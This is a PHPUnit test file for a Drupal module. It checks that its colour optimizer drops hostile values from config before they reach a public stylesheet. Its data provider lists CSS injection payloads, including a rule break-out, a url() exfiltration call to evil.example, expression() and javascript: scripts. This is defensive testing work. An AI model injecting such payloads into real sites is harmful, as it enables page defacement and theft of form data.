<?php

declare(strict_types=1);

namespace Drupal\Tests\apex_color\Unit\Service\Color;

use Drupal\apex\Service\RegionsProviderInterface;
use Drupal\apex\Service\Security\CssColorSanitizer;
use Drupal\apex_color\Service\Color\ColorAttributeProviderInterface;
use Drupal\apex_color\Service\Color\ColorOptimizer;
use Drupal\Core\Config\ConfigFactoryInterface;
use Drupal\Core\Config\ImmutableConfig;
use PHPUnit\Framework\Attributes\CoversClass;
use PHPUnit\Framework\Attributes\DataProvider;
use PHPUnit\Framework\Attributes\Group;
use PHPUnit\Framework\TestCase;

/**
 * Tests that ColorOptimizer sanitizes on the READ path.
 *
 * `RegionColorStateWriter` guards one POST endpoint only; `drush config:set`,
 * config import, snapshots, migrations and form alters write without it. What
 * this class returns is interpolated into a declaration published to
 * `public://apex/region-colors.css`, so an unvalidated value must meet a
 * validator here.
 *
 * The real `CssColorSanitizer` is used: a mock would only prove the
 * collaborator is called, not that a payload never reaches the stylesheet.
 *
 * @license SPDX-License-Identifier: GPL-2.0-or-later
 */
#[CoversClass(ColorOptimizer::class)]
#[Group('apex_color')]
#[Group('apex')]
final class ColorOptimizerTest extends TestCase {

  /**
   * Attribute keys the fake provider declares.
   *
   * @var list<string>
   */
  private const ATTRS = ['background', 'text'];

  /**
   * Region machine names the fake provider declares.
   *
   * @var list<string>
   */
  private const REGIONS = ['header', 'content'];

  /**
   * A value that never passed a validator, but is stored anyway.
   *
   * @return \Generator<string, array{string}>
   *   Payload name => the raw config value.
   */
  public static function hostileValues(): \Generator {
    // Declaration break-out: closes the rule and writes attacker CSS.
    yield 'rule break-out' => ['red;} html{display:none} .x{a:b'];
    // Attribute-selector + url() exfiltration of form values.
    yield 'url() exfiltration' => ['url(https://evil.example/?x=)'];
    // Legacy IE expression, still worth refusing.
    yield 'expression()' => ['expression(alert(1))'];
    // A scheme the sanitizer refuses outright.
    yield 'javascript scheme' => ['javascript:alert(1)'];
    // A comment used to smuggle the payload past a naive check.
    yield 'comment smuggling' => ['/*x*/red;} body{opacity:0'];
    // Not a color at all — an arbitrary declaration fragment.
    yield 'arbitrary declaration' => ['1px solid red'];
  }

  /**
   * A hostile config value never leaves the collector.
   */
  #[DataProvider('hostileValues')]
  public function testHostileConfigValueIsDropped(string $payload): void {
    $collected = $this->collect([
      'color__header_background' => $payload,
    ]);

    $this->assertSame(
      [],
      $collected,
      sprintf('A hostile value reached the stylesheet: %s', $payload),
    );
  }

  /**
   * One bad value does not cost the region its good ones.
   *
   * Dropping the whole region would let one bad import blank a site's colors.
   */
  public function testGoodValuesSurviveBesideABadOne(): void {
    $collected = $this->collect([
      'color__header_background' => '#123456',
      'color__header_text' => 'red;} html{display:none',
    ]);

    $this->assertSame(
      ['header' => ['background' => '#123456']],
      $collected,
    );
  }

  /**
   * Every format the write path accepts still gets through.
   *
   * The read guard must be exactly as permissive as the write guard, or
   * colors an admin successfully saved would silently stop rendering.
   */
  public function testLegitimateFormatsStillCollect(): void {
    $collected = $this->collect([
      'color__header_background' => '#abcdef',
      'color__header_text' => 'rgba(0, 0, 0, 0.5)',
      'color__content_background' => 'color-mix(in srgb, #fff 50%, #000)',
      'color__content_text' => 'CanvasText',
    ]);

    $this->assertSame(
      [
        'header' => [
          'background' => '#abcdef',
          'text' => 'rgba(0, 0, 0, 0.5)',
        ],
        'content' => [
          'background' => 'color-mix(in srgb, #fff 50%, #000)',
          'text' => 'CanvasText',
        ],
      ],
      $collected,
    );
  }

  /**
   * A gradient is refused, matching the write guard.
   *
   * `RegionColorStateWriter` calls `isValid()` without `$allowGradients`,
   * so a gradient could only have been stored by a path that bypassed it.
   */
  public function testGradientsAreRefused(): void {
    $this->assertSame(
      [],
      $this->collect([
        'color__header_background' => 'linear-gradient(red, blue)',
      ]),
    );
  }

  /**
   * Runs the collector over a fake theme config.
   *
   * @param array<string, string> $rawData
   *   The stored `{theme}.settings` data.
   *
   * @return array<string, array<string, string>>
   *   The collected per-region colors.
   */
  private function collect(array $rawData): array {
    $config = $this->createMock(ImmutableConfig::class);
    $config->method('getRawData')->willReturn($rawData);

    $configFactory = $this->createMock(ConfigFactoryInterface::class);
    $configFactory->method('get')->willReturn($config);

    $attributeProvider = $this->createMock(
      ColorAttributeProviderInterface::class,
    );
    $attributeProvider->method('getAttributeKeys')->willReturn(self::ATTRS);

    $regionsProvider = $this->createMock(RegionsProviderInterface::class);
    $regionsProvider->method('getAllRegions')->willReturn(self::REGIONS);

    $optimizer = new ColorOptimizer(
      $configFactory,
      $attributeProvider,
      $regionsProvider,
      new CssColorSanitizer(),
    );

    return $optimizer->collectColors('apex_theme');
  }

}
